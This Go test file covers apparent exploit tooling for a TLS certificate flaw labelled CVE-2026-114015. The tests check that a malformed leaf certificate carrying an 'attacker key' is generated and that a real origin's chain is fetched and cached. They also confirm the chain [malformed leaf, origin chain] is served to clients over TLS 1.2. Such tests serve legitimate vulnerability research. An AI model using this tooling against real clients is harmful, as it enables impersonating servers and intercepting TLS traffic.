package tls

import (
	"bufio"
	"bytes"
	"crypto/rand"
	"crypto/rsa"
	"crypto/tls"
	"crypto/x509"
	"encoding/asn1"
	"encoding/binary"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/http/httptest"
	"strconv"
	"testing"
	"time"
)

func TestCVE2026114015Identity(t *testing.T) {
	id, err := GenerateCVE2026114015Identity()
	if err != nil {
		t.Fatal(err)
	}

	if _, err := x509.ParseCertificate(id.MalformedLeafDER); err == nil {
		t.Fatal("malformed leaf unexpectedly parsed as a full X.509 certificate")
	}
	control, err := x509.ParseCertificate(id.ControlLeafDER)
	if err != nil {
		t.Fatalf("control leaf did not parse: %v", err)
	}
	if control.Subject.CommonName != CVE2026114015CommonName {
		t.Fatalf("unexpected common name %q", control.Subject.CommonName)
	}

	var outer asn1.RawValue
	if rest, err := asn1.Unmarshal(id.MalformedLeafDER, &outer); err != nil || len(rest) != 0 {
		t.Fatalf("malformed leaf outer encoding: rest=%d err=%v", len(rest), err)
	}
	var tbs asn1.RawValue
	if rest, err := asn1.Unmarshal(outer.Bytes, &tbs); err != nil || len(rest) != 0 {
		t.Fatalf("malformed leaf should contain only TBSCertificate: rest=%d err=%v", len(rest), err)
	}

	pub, err := x509.ParsePKIXPublicKey(id.SPKI)
	if err != nil {
		t.Fatal(err)
	}
	rsaPub, ok := pub.(*rsa.PublicKey)
	if !ok || !rsaPub.Equal(&id.Key.PublicKey) {
		t.Fatalf("SPKI does not match attacker key: %T", pub)
	}
}

func TestCVE2026114015ProviderCachesOriginChain(t *testing.T) {
	id, err := GenerateCVE2026114015Identity()
	if err != nil {
		t.Fatal(err)
	}
	fetches := 0
	p := &CVE2026114015Provider{
		identity: id,
		fetch: func(host string, port int) ([][]byte, error) {
			fetches++
			return [][]byte{append([]byte(nil), id.ControlLeafDER...)}, nil
		},
		cache:    make(map[string]*cve2026114015OriginEntry),
		inflight: make(map[string]chan struct{}),
	}
	first, err := p.CertificateForHost("example.com", 443)
	if err != nil {
		t.Fatal(err)
	}
	second, err := p.CertificateForHost("example.com", 443)
	if err != nil {
		t.Fatal(err)
	}
	if fetches != 1 {
		t.Fatalf("origin chain fetched %d times, want 1", fetches)
	}
	if len(first.Certificate) != 2 || len(second.Certificate) != 2 {
		t.Fatalf("unexpected chain lengths %d/%d", len(first.Certificate), len(second.Certificate))
	}
	if !bytes.Equal(first.Certificate[0], id.MalformedLeafDER) || !bytes.Equal(first.Certificate[1], id.ControlLeafDER) {
		t.Fatal("malformed certificate chain is not [malformed leaf, origin chain]")
	}
	if _, err := x509.ParseCertificate(second.Certificate[0]); err == nil {
		t.Fatal("served leaf[0] unexpectedly parses")
	}
}

func TestCVE2026114015FetchOriginChain(t *testing.T) {
	origin := httptest.NewTLSServer(http.HandlerFunc(func(http.ResponseWriter, *http.Request) {}))
	defer origin.Close()
	host, portStr, err := net.SplitHostPort(origin.Listener.Addr().String())
	if err != nil {
		t.Fatal(err)
	}
	port, err := strconv.Atoi(portStr)
	if err != nil {
		t.Fatal(err)
	}

	chain, err := FetchCVE2026114015OriginChain(host, port)
	if err != nil {
		t.Fatal(err)
	}
	if len(chain) == 0 || len(chain[0]) == 0 {
		t.Fatal("empty origin chain")
	}
	if originCert := origin.Certificate(); !bytes.Equal(chain[0], originCert.Raw) {
		t.Fatal("fetched origin leaf does not match TLS server certificate")
	}

	p, err := NewCVE2026114015Provider()
	if err != nil {
		t.Fatal(err)
	}
	cert, err := p.CertificateForHost(host, port)
	if err != nil {
		t.Fatal(err)
	}
	if len(cert.Certificate) < 2 || !bytes.Equal(cert.Certificate[1], origin.Certificate().Raw) {
		t.Fatal("provider did not build [malformed leaf, origin chain]")
	}
}

func TestCVE2026114015TLSConfigServesMalformedChain(t *testing.T) {
	id, err := GenerateCVE2026114015Identity()
	if err != nil {
		t.Fatal(err)
	}
	p := NewCVE2026114015ProviderForIdentity(id)
	cert, err := p.CertificateForOrigin([][]byte{id.ControlLeafDER})
	if err != nil {
		t.Fatal(err)
	}
	cfg := &tls.Config{
		Certificates: []tls.Certificate{*cert},
		MinVersion:   tls.VersionTLS12,
		MaxVersion:   tls.VersionTLS12,
	}

	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatal(err)
	}
	defer ln.Close()
	serverDone := make(chan error, 1)
	go func() {
		conn, err := ln.Accept()
		if err != nil {
			serverDone <- err
			return
		}
		defer conn.Close()
		serverDone <- tls.Server(conn, cfg).Handshake()
	}()

	conn, err := net.DialTimeout("tcp", ln.Addr().String(), 5*time.Second)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	_ = conn.SetDeadline(time.Now().Add(5 * time.Second))
	if _, err := conn.Write(buildCVE2026114015ClientHello("example.com")); err != nil {
		t.Fatal(err)
	}

	chain, err := readCVE2026114015CertificateFromServer(bufio.NewReader(conn))
	if err != nil {
		t.Fatal(err)
	}
	if len(chain) != 2 {
		t.Fatalf("server sent %d certificates, want 2", len(chain))
	}
	if !bytes.Equal(chain[0], id.MalformedLeafDER) {
		t.Fatal("certificate[0] is not the malformed leaf")
	}
	if _, err := x509.ParseCertificate(chain[0]); err == nil {
		t.Fatal("server-sent leaf[0] unexpectedly parses")
	}
	if !bytes.Equal(chain[1], id.ControlLeafDER) {
		t.Fatal("certificate[1] is not the real origin leaf")
	}
	_ = conn.Close()
	select {
	case <-serverDone:
	case <-time.After(2 * time.Second):
		t.Fatal("server handshake did not exit")
	}
}

func buildCVE2026114015ClientHello(serverName string) []byte {
	random := make([]byte, 32)
	_, _ = rand.Read(random)

	var body bytes.Buffer
	body.Write([]byte{0x03, 0x03})
	body.Write(random)
	body.WriteByte(0)
	binary.Write(&body, binary.BigEndian, uint16(2))
	binary.Write(&body, binary.BigEndian, uint16(0xc02f)) // ECDHE_RSA_AES128_GCM_SHA256
	body.Write([]byte{1, 0})

	var exts bytes.Buffer
	writeCVEExtension := func(typ uint16, data []byte) {
		binary.Write(&exts, binary.BigEndian, typ)
		binary.Write(&exts, binary.BigEndian, uint16(len(data)))
		exts.Write(data)
	}
	// server_name
	var sni bytes.Buffer
	binary.Write(&sni, binary.BigEndian, uint16(1+2+len(serverName)))
	sni.WriteByte(0)
	binary.Write(&sni, binary.BigEndian, uint16(len(serverName)))
	sni.WriteString(serverName)
	writeCVEExtension(0x0000, sni.Bytes())
	// supported_groups: x25519
	writeCVEExtension(0x000a, []byte{0x00, 0x02, 0x00, 0x1d})
	// ec_point_formats: uncompressed
	writeCVEExtension(0x000b, []byte{0x01, 0x00})
	// signature_algorithms: rsa_pss_rsae_sha256, rsa_pkcs1_sha256
	writeCVEExtension(0x000d, []byte{0x00, 0x04, 0x08, 0x04, 0x04, 0x01})
	binary.Write(&body, binary.BigEndian, uint16(exts.Len()))
	body.Write(exts.Bytes())

	handshake := make([]byte, 0, 4+body.Len())
	handshake = append(handshake, 1, byte(body.Len()>>16), byte(body.Len()>>8), byte(body.Len()))
	handshake = append(handshake, body.Bytes()...)

	record := make([]byte, 0, 5+len(handshake))
	record = append(record, 22, 0x03, 0x01, byte(len(handshake)>>8), byte(len(handshake)))
	return append(record, handshake...)
}

func readCVE2026114015CertificateFromServer(r io.Reader) ([][]byte, error) {
	var hs []byte
	for {
		var hdr [5]byte
		if _, err := io.ReadFull(r, hdr[:]); err != nil {
			return nil, err
		}
		if hdr[0] != 22 {
			return nil, fmt.Errorf("unexpected TLS record type %d", hdr[0])
		}
		length := int(binary.BigEndian.Uint16(hdr[3:5]))
		payload := make([]byte, length)
		if _, err := io.ReadFull(r, payload); err != nil {
			return nil, err
		}
		hs = append(hs, payload...)
		for len(hs) >= 4 {
			typ := hs[0]
			msgLen := int(hs[1])<<16 | int(hs[2])<<8 | int(hs[3])
			if len(hs) < 4+msgLen {
				break
			}
			body := hs[4 : 4+msgLen]
			hs = hs[4+msgLen:]
			switch typ {
			case 11:
				return parseCVE2026114015CertificateMessage(body)
			case 14:
				return nil, io.EOF
			}
		}
	}
}

func parseCVE2026114015CertificateMessage(body []byte) ([][]byte, error) {
	if len(body) < 3 {
		return nil, io.ErrUnexpectedEOF
	}
	total := int(body[0])<<16 | int(body[1])<<8 | int(body[2])
	if total > len(body)-3 {
		return nil, io.ErrUnexpectedEOF
	}
	pos := 3
	end := pos + total
	var chain [][]byte
	for pos+3 <= end {
		n := int(body[pos])<<16 | int(body[pos+1])<<8 | int(body[pos+2])
		pos += 3
		if pos+n > end {
			return nil, io.ErrUnexpectedEOF
		}
		chain = append(chain, append([]byte(nil), body[pos:pos+n]...))
		pos += n
	}
	if pos != end {
		return nil, fmt.Errorf("trailing certificate list bytes: %d", end-pos)
	}
	return chain, nil
}
